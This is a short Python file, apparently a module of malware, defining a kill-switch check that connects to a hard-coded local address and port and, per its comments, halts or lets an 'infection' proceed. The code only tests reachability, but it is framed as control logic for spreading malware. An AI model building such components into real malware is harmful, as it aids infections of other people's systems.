# killswitch.py
import socket

def check_kill_switch(domain: str = "192.168.43.3", port: int = 5000, timeout: int = 6) -> bool:
    """
    Returns True if domain is reachable → ABORT (kill switch active)
    Returns False if unreachable → PROCEED (infection continues)
    """
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((domain, port))
        s.close()
        print("[KILL-SWITCH] Domain alive → aborting")
        return True
    except:
        print("[KILL-SWITCH] Domain dead → proceeding")
        return False